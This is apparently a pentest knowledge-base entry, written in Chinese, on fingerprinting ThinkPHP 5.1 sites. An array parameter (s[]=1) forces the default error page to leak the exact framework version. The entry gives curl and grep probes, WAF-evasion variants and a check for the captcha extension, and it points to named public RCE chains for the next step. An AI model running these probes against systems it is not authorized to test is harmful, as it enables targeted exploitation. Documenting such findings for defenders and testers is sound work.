# ThinkPHP 5.1 默认异常页：app_debug=false 仍泄露精确框架版本

## 一句话结论
`GET /index.php?s[]=1`（把 `s` 传成数组）会触发框架内部类型错误、进入 ThinkPHP 自带的异常/错误页。**即使 `app_debug=false`**（响应里没有 trace、没有绝对路径、没有行号、没有 SQL），该模板仍会渲染被 HTML 注释包裹的 copyright 块：

```html
<!-- <div class="copyright">
        <a title="官方网站" href="http://www.thinkphp.cn">ThinkPHP</a>
        <span>V5.1.41 LTS</span>
        <span>{ 十年磨一剑-为API开发设计的高性能框架 }</span>
    </div> -->
```

响应 `HTTP 500` / `content-length 6651` / 正文「系统发生错误 / 页面错误！请稍后再试～」。版本号精确到补丁位，可直接映射到该版本的公开利用链。

**关键区分**：这不是 debug 页。`app_debug=true` 的页面通常 >30KB，含 `[8] ErrorException in Xxx.php line NNN`、`Stack trace`、`Database Config`、绝对路径。本条是「debug 已关、但异常页模板没被替换」——泄露面窄得多，却足以定点选型。

## 前置条件
- 目标为 ThinkPHP 5.1.x（本例 V5.1.41 LTS），公网可达。
- `app_debug=false`（若为 true，改用源码窗打法，见 kb#thinkphp51-app-debug-array-param-500-source-window-proxy-api）。
- 未替换默认异常页模板 `thinkphp/tpl/think_exception.tpl`（官方骨架默认如此，很多项目从不改）。
- 直连源站：`curl -k --noproxy '*'`（走 mitm 代理会 TLS EOF / 改写 body = 假阴性）；nginx 前置不影响。
- 零账号 / 零 Cookie / 零 Token。

## 复现步骤

### 0) 一击判定
```bash
H='https://<HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -k --noproxy '*' -m 20 -A "$UA" -D hdr1.txt -o body1.html \
  -w '[%{http_code} %{size_download}B]\n' "$H/index.php?s[]=1"
```
本实例期望：`[500 6651B]`。
判据：`body1.html` 含 `V5.1.41 LTS`（或任意 `Vx.y.z LTS`）。

### 1) 抽版本 + 判定 app_debug 状态
```bash
grep -oE 'V[0-9]+\.[0-9]+\.[0-9]+( LTS)?' body1.html | sort -u
grep -cE '(Stack trace|\.php.*line|/www/wwwroot|SQLSTATE|ErrorException)' body1.html
```
- 版本串命中 + 上面计数 `0` → **本条场景**：默认异常页未替换，但 debug 已关。
- 版本串命中 + 计数 `>0` → 真 debug 页，直接把该页当源码窗用（控制器源码、内网地址、库口令都可能在里面）。
- 无版本串 → 模板已自定义，本条不成立。

### 2) 对照组：排除「所有错误页都长这样」
```bash
curl -sS -k --noproxy '*' -A "$UA" -o /dev/null -w 'biz404 %{http_code} %{size_download}B\n' "$H/zzqnotexist404"
curl -sS -k --noproxy '*' -A "$UA" -o /dev/null -w 'nginx404 %{http_code} %{size_download}B\n' "$H/application/database.php"
```
本实例：`biz404 302 0B`（统一鉴权重定向到 /signin）、`nginx404 404 475B`（nginx 的 `<h3>404!</h3>`）。
两者的体量与 500/6651B 完全不同 ⇒ 6651B 那页确实由框架异常处理器产出，不是前置层兜底页。

### 3) 扩展面：think-captcha 是否在位
```bash
curl -sS -k --noproxy '*' -A "$UA" -o cap.png \
  -w 'captcha %{http_code} %{content_type} %{size_download}B\n' "$H/index.php?s=captcha"
```
本实例：`200 image/png 1939B`（250x62 PNG）⇒ `think-captcha` 已安装。
这一步价值在于：5.1.x 的 `captcha` 路由 `_method=__construct` 链需要 captcha 扩展在位；返回 PNG 即前提具备，返回 404/500 则该链大概率不适用，不必盲试。

### 4) 触发点随版本/部署调整
| 场景 | 触发 URL |
|---|---|
| TP5.0 / 5.1 默认入口 | `/index.php?s[]=1` |
| index.php 被隐藏/伪静态 | `/?s[]=1` |
| 需要走具体控制器 | `/index.php/index/index?x[]=1` |
| 通用思路 | 任何「框架期望标量、实际收到数组」的参数：`?id[]=1` `?page[]=1` `?name[]=1` |

## 判据速查
| 观测 | 结论 |
|---|---|
| 500 / ~6651B / body 含 `Vx.y.z LTS` / 无 trace | 默认异常页未替换，精确版本泄露（本条） |
| 500 且 >30KB，含 line/路径/Stack trace | `app_debug=true`，升级为源码/配置泄露 |
| 302 或小体积固定页 | 被前置统一拦截或站点已自定义错误页，版本泄露不成立 |
| `/index.php?s=captcha` 返回 `image/png` | think-captcha 在位，captcha 链前提具备 |
| 同模板多域名复现 | 站群/多 vhost 共用骨架，可批量指纹 |
| 版本串在 HTML 注释里、正文只显示「页面错误」 | 正常，需 grep 原始 HTML 而不是渲染文本 |

## 影响
- 把「盲试 N-day」变成「定点选型」：拿到 `V5.1.41 LTS` 后可直接查该补丁位对应的公开链（`captcha` 的 `_method=__construct`、`\think\app` / `\think\Container` invokefunction 等），并据第 3 步快速判断前提是否具备。
- 版本号 + 扩展清单（captcha 有无）合起来能显著压缩探测成本，也便于判断目标是否漏打已知补丁。
- 本身不取得权限，定级 low；但它是后续链的**前置判据**，不应忽略。
- 与同族条目区别：
  - kb#thinkphp51-app-debug-array-param-500-source-window-proxy-api：`app_debug=true`，数组参数换来源码/内网地址/配置真值。
  - kb#thinkphp8-payapi-callback-notify-error-page-version-property：TP8，异常页同时泄露版本与内部属性名。
  - 本条：`app_debug=false`，**只有版本号**——最容易被人以为"没东西"而跳过的一类。

## 常见失败原因
1. **走平台 / 本机 mitm 代理**：TLS 握手 EOF 或 body 被改写 → 全阴性。必须 `--noproxy '*'`。
2. **`s[]=1` 被前置 WAF 拦成 403/302**：换等价触发点（`?id[]=1`、`?page[]=1`、`/index.php/index/index?x[]=1`），或降低参数名猜测性。
3. **index.php 被重写隐藏**：先 `GET /` 看是否 SPA/跳转，再试 `/?s[]=1`。
4. **只看渲染后的文字**：版本串在 HTML 注释里，用 `grep` 抓原始 body，别肉眼看截图。
5. **把 500 一律当成"服务端崩了"**：本族 500 是**可控触发**的确定性响应，长度稳定、可复现是判据的一部分。
6. **把 `app_debug=false` 误读为"无泄露"**：模板未替换照样吐版本；反过来页面很大时也别当成模板泄露，先数 `line`/路径判断是不是 debug 页。

## 证伪条件
- `/index.php?s[]=1` 返回不带 `Vx.y.z LTS` 的通用 500 页，或 302/404 ⇒ 版本泄露不成立。
- 返回的版本串是硬编码在页面里的静态文案（对任意路径都一样出现）⇒ 不是框架异常页泄露，需按静态文案处理。

## 验证边界
- 仅 4 类只读 GET（触发页 + 两个对照组 + captcha），零账号、零写入、未尝试任何 RCE 链。
- 未取得任何权限；本条为暴露面信息泄露 + 后续选型判据。